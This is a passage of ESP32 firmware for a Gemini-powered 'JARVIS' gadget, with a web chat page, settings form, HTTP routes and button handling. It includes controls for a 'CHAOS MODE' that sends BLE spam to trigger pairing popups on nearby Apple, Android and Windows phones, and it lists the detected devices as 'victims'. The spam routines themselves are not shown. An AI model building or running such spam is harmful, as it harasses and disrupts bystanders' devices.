.u{align-self:flex-start;background:#1d3b4d}.j{align-self:flex-end;background:#16232d;border:1px solid #234}.e{align-self:center;color:#ff7b7b;font-size:13px}
.row{display:flex;gap:8px}.row input{flex:1}
.moods{display:flex;flex-wrap:wrap;gap:6px}.moods button{flex:1 1 30%;font-size:13px;padding:9px}
.chaos-box{border:2px solid var(--r);border-radius:12px;padding:10px;background:#1a0505;animation:pulse 1s infinite}
@keyframes pulse{0%,100%{border-color:var(--r)}50%{border-color:#ff7700}}
a{color:var(--c)}.chaos-active{color:var(--r);font-weight:bold;text-align:center;font-size:14px}
.victim{padding:4px 8px;border-radius:8px;background:#1a1a2e;margin:2px 0;font-size:12px}
.bar{height:6px;border-radius:3px;background:#00e5ff;margin-bottom:2px}
</style></head><body><div class="w"><h1>J.A.R.V.I.S  v3.0</h1>)HTML";

const char PAGE_CHAT[] PROGMEM = R"HTML(<div class="s" id="status">متصل 🟢 — <a href="/settings">الإعدادات</a></div>
<div class="card"><div id="log"></div></div>
<div class="card"><div class="row"><input id="q" placeholder="احچي ويه جارفس..." autocomplete="off"><button id="sb" onclick="send()">إرسال</button></div></div>
<div class="card" id="chaos-section">
  <div class="chaos-active" id="chaos-label" style="display:none">🔴 CHAOS MODE v3.0 — BLE SPAM + WiFi Chaos!</div>
  <div class="row" style="margin-bottom:8px">
    <button class="r" onclick="chaos(true)">😈 CHAOS</button>
    <button class="g" onclick="chaos(false)">😇 إيقاف</button>
    <button class="o" onclick="wifiScan()">📡 WiFi Scan</button>
  </div>
  <div style="margin-bottom:8px">
    <label>BLE SPAM Target:</label>
    <select id="spamType" onchange="setSpam(this.value)">
      <option value="0">🍎 Apple (AirDrop Popup)</option>
      <option value="1">🤖 Android (Fast Pair)</option>
      <option value="2">🪟 Windows (Swift Pair)</option>
      <option value="3" selected>🔥 الكل (دور)</option>
    </select>
  </div>
  <label>ضحايا البلوتوث:</label>
  <div id="victims" style="margin-top:6px;min-height:20px">لا يوجد بعد...</div>
</div>
<div class="card">
  <label>WiFi Networks:</label>
  <div id="wifilist" style="font-size:12px;min-height:20px;margin-top:4px">اضغط 📡 للمسح</div>
</div>
<div class="card"><label>مشاعر العيون</label><div class="moods">
<button class="g" onclick="mood('happy')">😊</button><button class="g" onclick="mood('surprised')">😮</button><button class="g" onclick="mood('love')">😍</button>
<button class="g" onclick="mood('angry')">😠</button><button class="g" onclick="mood('sad')">😢</button><button class="g" onclick="mood('chaos')">😈</button></div>
<div class="row" style="margin-top:8px"><input id="t" placeholder="Text on screen (English)"><button class="g" onclick="say()">اعرض</button></div></div>
<script>
let seq=-1,busy=false;const log=document.getElementById('log'),q=document.getElementById('q'),sb=document.getElementById('sb');
function add(c,t){const d=document.createElement('div');d.className='m '+c;d.textContent=t;log.appendChild(d);log.scrollTop=1e9;return d}
async function st(){try{const r=await fetch('/api/state');return await r.json()}catch(e){return null}}
async function init(){const s=await st();if(s){seq=s.seq;updateUI(s);}add('j','هلا بيك! JARVIS v3.0 جاهز 😈')}
function sigBar(rssi){const p=Math.max(0,Math.min(100,(rssi+100)*2));const c=p>60?'#07e0':p>30?'#ffe0':'#f800';return `<div class="bar" style="width:${p*0.6}px;background:${c}"></div>`}
function updateUI(s){
  document.getElementById('chaos-label').style.display=s.chaos?'block':'none';
  document.getElementById('status').innerHTML=s.chaos?'🔴 CHAOS MODE — <a href="/settings">الإعدادات</a>':'متصل 🟢 — <a href="/settings">الإعدادات</a>';
  if(s.victims&&s.victims.length){
    document.getElementById('victims').innerHTML=s.victims.map(v=>
      `<div class="victim">${sigBar(v.rssi)}📱 ${v.name||v.addr} <span style="color:#aaa">${v.rssi}dBm</span></div>`
    ).join('');
  }
  if(s.wifi&&s.wifi.length){
    document.getElementById('wifilist').innerHTML=s.wifi.map(w=>
      `<div class="victim">${sigBar(w.rssi)}${w.enc?'🔒':'🔓'} ${w.ssid||'(hidden)'} <span style="color:#aaa">ch${w.ch} ${w.rssi}dBm</span></div>`
    ).join('');
  }
}
async function send(){const t=q.value.trim();if(!t||busy)return;q.value='';add('u',t);busy=true;sb.disabled=true;
const w=add('j','...يفكر 🤔');const r=await fetch('/api/chat',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'msg='+encodeURIComponent(t)});
if(r.status!=200){w.textContent='مشغول هسه، جرب بعد شوية';busy=false;sb.disabled=false;return}
const start=seq;for(let i=0;i<120;i++){await new Promise(x=>setTimeout(x,700));const s=await st();if(s&&s.seq!=start&&!s.busy){seq=s.seq;updateUI(s);
if(s.error){w.className='m e';w.textContent='خطأ: '+s.error}else w.textContent=s.reply;break}}busy=false;sb.disabled=false;q.focus()}
q.addEventListener('keydown',e=>{if(e.key==='Enter')send()});
function mood(m){fetch('/api/mood?m='+m)}
function say(){const t=document.getElementById('t');fetch('/api/say?t='+encodeURIComponent(t.value));t.value=''}
async function chaos(on){await fetch('/api/chaos?on='+(on?'1':'0'));const s=await st();if(s)updateUI(s);}
async function wifiScan(){
  document.getElementById('wifilist').innerHTML='🔍 جاري المسح...';
  await fetch('/api/wifi_scan');
  await new Promise(x=>setTimeout(x,4000));
  const s=await st();if(s)updateUI(s);
}
async function setSpam(t){await fetch('/api/spam_type?t='+t);}
setInterval(async()=>{const s=await st();if(s)updateUI(s);},3000);
init();</script></div></body></html>)HTML";

String settingsForm(bool setup){
  String h=FPSTR(PAGE_HEAD);
  h+=setup?"<div class='s'>إعداد جارفس ULTRA v3.0</div>":"<div class='s'><a href='/'>رجوع للمحادثة</a></div>";
  h+="<form method='POST' action='/save'><div class='card'>";
  h+="<label>شبكة الواي فاي</label>";
  if(setup){
    int n=WiFi.scanComplete();
    h+="<select onchange=\"document.getElementById('ss').value=this.value\"><option value=''>— اختر شبكة —</option>";
    for(int i=0;i<n&&i<20;i++){String s=htmlEscape(WiFi.SSID(i));h+="<option value=\""+s+"\">"+s+" ("+String(WiFi.RSSI(i))+")</option>";}
    h+="</select>";
  }
  h+="<input id='ss' name='ssid' placeholder='اسم الشبكة' value=\""+htmlEscape(cfgSsid)+"\">";
  h+="<input name='pass' type='password' placeholder='"+String(cfgPass.length()?"الباسورد (فارغ = نفس الباسورد)":"باسورد الواي فاي")+"'>";
  h+="</div><div class='card'><label>مفتاح Gemini API — من aistudio.google.com</label>";
  h+="<input name='key' type='password' placeholder='"+String(cfgKey.length()?"محفوظ ✓ (فارغ = نفس المفتاح)":"AQ. أو AIza...")+"'>";
  h+="<label>الموديل (gemini-2.5-flash أو gemini-1.5-flash)</label>";
  h+="<input name='model' value=\""+htmlEscape(cfgModel)+"\">";
  h+="<label>اسمك</label><input name='name' value=\""+htmlEscape(cfgName)+"\">";
  h+="<label>IP جهاز CONSOLE (CYD) — اختياري</label>";
  h+="<input name='console_ip' placeholder='192.168.69.xxx' value=\""+htmlEscape(cfgConsoleIP)+"\">";
  h+="<label>نوع BLE SPAM الافتراضي</label>";
  h+="<select name='spam_type'>";
  h+="<option value='0'"+String(bleSpamType==0?" selected":"")+" >Apple (AirDrop)</option>";
  h+="<option value='1'"+String(bleSpamType==1?" selected":"")+" >Android (Fast Pair)</option>";
  h+="<option value='2'"+String(bleSpamType==2?" selected":"")+" >Windows (Swift Pair)</option>";
  h+="<option value='3'"+String(bleSpamType==3?" selected":"")+" >الكل (دور)</option>";
  h+="</select>";
  h+="</div><button style='width:100%'>حفظ وإعادة تشغيل</button></form>";
  if(!setup) h+="<div class='card'><button class='g' style='width:100%' onclick=\"if(confirm('مسح كل الإعدادات؟'))location='/forget'\">مسح كل الإعدادات</button></div>";
  h+="</div></body></html>";
  return h;
}

void handleSave(){
  String s=server.arg("ssid"),p=server.arg("pass"),k=server.arg("key");
  String m=server.arg("model"),n=server.arg("name"),ci=server.arg("console_ip");
  String st=server.arg("spam_type");
  s.trim();k.trim();m.trim();n.trim();ci.trim();
  if(s.length()) prefs.putString("ssid",s);
  if(p.length()) prefs.putString("pass",p);
  if(k.length()) prefs.putString("key",k);
  if(m.length()) prefs.putString("model",m);
  if(n.length()) prefs.putString("name",n);
  if(ci.length()) prefs.putString("console_ip",ci);
  if(st.length()) prefs.putInt("spam_type",st.toInt());
  String h=FPSTR(PAGE_HEAD);
  h+="<div class='card' style='text-align:center'>✅ انحفظ. جارفس يعيد التشغيل...<br><br>بعد دقيقة: <b dir='ltr'>http://jarvis.local</b></div></div></body></html>";
  server.send(200,"text/html; charset=utf-8",h);
  delay(1500);ESP.restart();
}

void setupRoutes(){
  server.on("/",HTTP_GET,[](){
    touch();
    if(apMode){server.send(200,"text/html; charset=utf-8",settingsForm(true));return;}
    String h=FPSTR(PAGE_HEAD);h+=FPSTR(PAGE_CHAT);
    server.send(200,"text/html; charset=utf-8",h);
  });
  server.on("/settings",HTTP_GET,[](){server.send(200,"text/html; charset=utf-8",settingsForm(apMode));});
  server.on("/save",HTTP_POST,handleSave);
  server.on("/forget",HTTP_GET,[](){
    prefs.clear();
    server.send(200,"text/html; charset=utf-8","<meta charset='utf-8'>تم المسح. إعادة تشغيل...");
    delay(1000);ESP.restart();
  });
  server.on("/api/chat",HTTP_POST,[](){
    String msg=server.arg("msg");msg.trim();
    if(!msg.length()){server.send(400,"application/json","{\"ok\":false}");return;}
    bool ok=askAI(msg);
    server.send(ok?200:409,"application/json",ok?"{\"ok\":true}":"{\"ok\":false,\"busy\":true}");
  });
  server.on("/api/state",HTTP_GET,[](){
    JsonDocument d;
    xSemaphoreTake(aiLock,portMAX_DELAY);
    d["busy"]=(bool)aiBusy;d["seq"]=aiSeq;d["reply"]=aiLastReply;d["screen"]=aiLastScreen;d["error"]=aiError;
    xSemaphoreGive(aiLock);
    d["mood"]=MOOD_NAMES[mood];d["time"]=clockStr();d["sleeping"]=isSleeping();d["chaos"]=chaosMode;
    // BT victims
    JsonArray va=d["victims"].to<JsonArray>();
    for(int i=0;i<victimCount;i++){
      JsonObject v=va.add<JsonObject>();
      v["name"]=victims[i].name;v["addr"]=victims[i].addr;v["rssi"]=victims[i].rssi;
    }
    // WiFi nets
    JsonArray wa=d["wifi"].to<JsonArray>();
    for(int i=0;i<wifiNetCount;i++){
      JsonObject w=wa.add<JsonObject>();
      w["ssid"]=wifiNets[i].ssid;w["rssi"]=wifiNets[i].rssi;w["ch"]=wifiNets[i].ch;w["enc"]=wifiNets[i].enc;
    }
    String o;serializeJson(d,o);
    server.send(200,"application/json",o);
  });
  server.on("/api/mood",HTTP_GET,[](){touch();setMood(moodFromName(server.arg("m")),20000);server.send(200,"application/json","{\"ok\":true}");});
  server.on("/api/say",HTTP_GET,[](){touch();String t=asciiOnly(server.arg("t"));if(t.length()) showBubble(t,12000);server.send(200,"application/json","{\"ok\":true}");});
  server.on("/api/chaos",HTTP_GET,[](){
    touch();
    bool on=server.arg("on")=="1";
    if(on&&!chaosMode) startChaos();
    else if(!on&&chaosMode) stopChaos();
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.on("/api/wifi_scan",HTTP_GET,[](){
    // بدء مسح WiFi في الخلفية
    WiFi.scanNetworks(true, true);
    showWifiScan=true; wifiScanUntil=millis()+15000;
    // بعد 4 ثواني خذ النتائج
    server.send(200,"application/json","{\"ok\":true,\"scanning\":true}");
  });
  server.on("/api/spam_type",HTTP_GET,[](){
    int t=server.arg("t").toInt();
    if(t>=0&&t<=3){bleSpamType=t;prefs.putInt("spam_type",t);}
    server.send(200,"application/json","{\"ok\":true}");
  });
  // CONSOLE API — جارفس يتلقى أوامر من CONSOLE
  server.on("/api/console_cmd",HTTP_POST,[](){
    String body=server.arg("plain");
    JsonDocument d;
    if(!deserializeJson(d,body)){
      const char *cmd=d["cmd"];
      if(cmd){
        String c=String(cmd);
        if(c=="chaos_on"&&!chaosMode) startChaos();
        else if(c=="chaos_off"&&chaosMode) stopChaos();
        else if(c=="mood") setMood(moodFromName(d["mood"]|"normal"),15000);
        else if(c=="say") showBubble(asciiOnly(d["text"]|""),8000);
      }
    }
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.onNotFound([](){
    if(apMode){server.sendHeader("Location","http://192.168.4.1/",true);server.send(302,"text/plain","");}
    else server.send(404,"text/plain","Not found");
  });
}

// ─── WiFi ─────────────────────────────────────────────────────
void startAP(){
  apMode=true;
  WiFi.mode(WIFI_AP_STA);WiFi.scanNetworks(true);
  WiFi.softAP("Jarvis-Setup");delay(200);
  dns.start(53,"*",WiFi.softAPIP());
  setMood(M_SURPRISED);
}

bool connectSTA(){
  WiFi.mode(WIFI_STA);WiFi.setHostname("jarvis");
  WiFi.begin(cfgSsid.c_str(),cfgPass.c_str());
  uint32_t t0=millis();
  while(WiFi.status()!=WL_CONNECTED&&millis()-t0<20000){
    tLookX=20*sin(millis()/300.0);
    gfx->fillScreen(C_BG);drawEyes(52,0.7);
    gfx->setTextSize(1);gfx->setTextColor(C_DIM);
    gfx->setCursor(8,112);gfx->print("Connecting to ");gfx->setTextColor(C_WHITE);gfx->print(cfgSsid);
    gfx->flush();delay(30);
  }
  return WiFi.status()==WL_CONNECTED;
}

// ─── Buttons ──────────────────────────────────────────────────
Btn bL{BTN_L},bR{BTN_R};
bool bothDown=false;uint32_t bothT0=0;bool bothFired=false;

const char *FACT_PROMPTS[]={
  "Tell me one mind-blowing true science fact.",
  "Tell me one surprising fact about Baghdad or ancient Mesopotamia.",
  "Tell me one amazing fact about space that most people don't know.",
  "Give me a clever life insight in one sentence.",
  "What is happening in my CHAOS MODE right now? Tell me dramatically.",
};

void onShort(bool left){
  bool wasSleeping=isSleeping();touch();infoUntil=0;showWifiScan=false;
  if(left){
    setMood(M_HAPPY,5000);
    if(wasSleeping) showBubble("Awake! Hello "+asciiOnly(cfgName.length()?cfgName:String("Jka")),4000);
    else{const char *g[]={"Hello ","At your service, ","Ready, ","Standing by, "};showBubble(String(g[random(4)])+asciiOnly(cfgName.length()?cfgName:String("Jka")),4000);}
  } else {
    setMood((Mood)((mood+1)%M_COUNT),15000);
  }
}
void onLong(bool left){
  touch();
  if(left){
    if(!askAI(FACT_PROMPTS[random(5)])) showBubble(apMode?"Setup WiFi first":"Thinking already...",3000);
  } else {
    // RIGHT long: دور بين Info و WiFi Scan
    if(showWifiScan){ showWifiScan=false; infoUntil=millis()+8000; }
    else if(millis()<infoUntil){ infoUntil=0; }
    else {
      // ابدأ WiFi scan
      WiFi.scanNetworks(true, true);
      showWifiScan=true; wifiScanUntil=millis()+15000;
      showBubble("Scanning WiFi...",2000);
      // بعد 4 ثواني خذ النتائج
    }
  }
}

void pollBtn(Btn &b,bool left){
  bool pressed=digitalRead(b.pin)==LOW;
  uint32_t now=millis();
  if(pressed&&!b.down){b.down=true;b.t0=now;b.longDone=false;}
  else if(pressed&&b.down&&!b.longDone&&now-b.t0>900){b.longDone=true;onLong(left);}
  else if(!pressed&&b.down){b.down=false;if(!b.longDone&&now-b.t0>30) onShort(left);}
}

void pollBoth(){
  bool l=digitalRead(BTN_L)==LOW,r=digitalRead(BTN_R)==LOW;
  uint32_t now=millis();
  if(l&&r&&!bothDown){bothDown=true;bothT0=now;bothFired=false;}
  else if(l&&r&&bothDown&&!bothFired&&now-bothT0>3000){
    bothFired=true;
    if(chaosMode) stopChaos();
    else startChaos();
  }
  if((!l||!r)&&bothDown){bothDown=false;}
}

// ─── WiFi Scan collector (non-blocking) ───────────────────────
void collectWifiScan(){
  int n=WiFi.scanComplete();
  if(n==WIFI_SCAN_RUNNING) return;
  if(n>=0){
    wifiNetCount=0;
    for(int i=0;i<n&&i<WIFI_MAX;i++){
      wifiNets[wifiNetCount++]={WiFi.SSID(i),WiFi.RSSI(i),(uint8_t)WiFi.channel(i),WiFi.encryptionType(i)!=WIFI_AUTH_OPEN};
    }
    WiFi.scanDelete();
  }
}

// ─── Setup / Loop ─────────────────────────────────────────────
void setup(){
  Serial.begin(115200);
  pinMode(PIN_BL,OUTPUT);digitalWrite(PIN_BL,HIGH);
  pinMode(BTN_L,INPUT_PULLUP);
  pinMode(BTN_R,INPUT);
  randomSeed(esp_random());

  gfx->begin();gfx->fillScreen(C_BG);gfx->flush();

  prefs.begin("jarvis",false);
  if(digitalRead(BTN_L)==LOW&&digitalRead(BTN_R)==LOW){
    prefs.clear();
    gfx->setTextColor(C_ACC);gfx->setTextSize(2);gfx->setCursor(20,55);gfx->print("Settings reset");
    gfx->flush();delay(1500);
  }
  cfgSsid      = prefs.getString("ssid","");
  cfgPass      = prefs.getString("pass","");
  cfgKey       = prefs.getString("key", DEFAULT_GEMINI_KEY);
  if(!prefs.isKey("key")) prefs.putString("key", cfgKey);
  cfgModel     = prefs.getString("model", DEFAULT_MODEL);
  cfgName      = prefs.getString("name","Jka");
  cfgConsoleIP = prefs.getString("console_ip","");
  bleSpamType  = prefs.getInt("spam_type", 3);

  memLoad();

  aiLock=xSemaphoreCreateMutex();
  xTaskCreatePinnedToCore(aiTask,"ai",16384,nullptr,1,nullptr,0);

  bootAnimation();touch();

  if(cfgSsid.length()&&connectSTA()){
    apMode=false;
    configTzTime("<+03>-3","pool.ntp.org","time.google.com");
    MDNS.begin("jarvis");MDNS.addService("http","tcp",80);
    setMood(M_HAPPY,4000);
    showBubble(cfgKey.length()?"ULTRA v3.0 online! jarvis.local":"Add AI key: jarvis.local/settings",7000);
    // مسح WiFi أولي
    WiFi.scanNetworks(true, true);
  } else {
    startAP();
  }

  setupRoutes();server.begin();
}

uint32_t lastFrame=0,lastWifiCheck=0,lastScanCollect=0;

void loop(){
  if(apMode) dns.processNextRequest();
  server.handleClient();
  pollBoth();
  pollBtn(bL,true);
  pollBtn(bR,false);

  uint32_t now=millis();
  if(moodUntil&&now>moodUntil){mood=M_NORMAL;moodUntil=0;}
  if(!apMode&&now-lastWifiCheck>10000){lastWifiCheck=now;if(WiFi.status()!=WL_CONNECTED)WiFi.reconnect();}
  if(chaosMode) chaosTick();

  // جمع نتائج WiFi scan
  if(now-lastScanCollect>1000){ lastScanCollect=now; collectWifiScan(); }

  if(now-lastFrame>=33){lastFrame=now;render();}
}
